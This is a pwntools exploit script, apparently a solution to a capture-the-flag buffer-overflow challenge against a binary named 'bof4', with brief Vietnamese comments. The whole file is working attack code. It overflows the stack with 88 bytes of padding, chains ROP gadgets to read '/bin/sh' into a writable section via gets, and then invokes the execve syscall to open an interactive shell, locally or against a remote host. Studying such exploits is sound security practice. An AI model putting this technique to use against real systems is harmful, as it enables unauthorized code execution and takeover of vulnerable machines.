from pwn import *

context.terminal = ['tmux', 'splitw']
context.log_level = 'debug' 

exe = ELF('./bof4', checksec=False)

context.binary = exe

info = lambda msg: log.info(msg)
sla = lambda msg, data: p.sendlineafter(msg, data)
sa = lambda msg, data: p.sendafter(msg, data)
sl = lambda data: p.sendline(data)
s = lambda data: p.send(data)
sln = lambda msg, num: sla(msg, str(num).encode())
sn = lambda msg, num: sa(msg, str(num).encode())

def GDB():
    if not args.REMOTE:
        gdb.attach(p, gdbscript='''

        c
        ''')
        input()

if args.REMOTE:
    p = remote('host', port)
else:
    p = process(exe.path)


pop_rdi = 0x000000000040220e
pop_rsi = 0x00000000004015ae
pop_rdx = 0x00000000004043e4
pop_rax = 0x0000000000401001 
syscall = 0x000000000040132e
rw_section = 0x406e00
#system("/bin/sh")
#execve("/bin/sh", arg, env)
payload = b'A'*88
payload += p64(pop_rdi) + p64(rw_section)
payload += p64(exe.sym['gets'])         #Nhap vao chuoi /bin/sh
#thuc thi execve(/"bin/sh',0,0)
payload += p64(pop_rdi) + p64(rw_section)
payload += p64(pop_rsi) + p64(0)
payload += p64(pop_rdx) + p64(0)
payload += b'B'*0x28
payload += p64(pop_rax) + p64(0x3b)
payload += p64(syscall)

sla(b'something: ', payload)
sl(b'/bin/sh')

p.interactive() 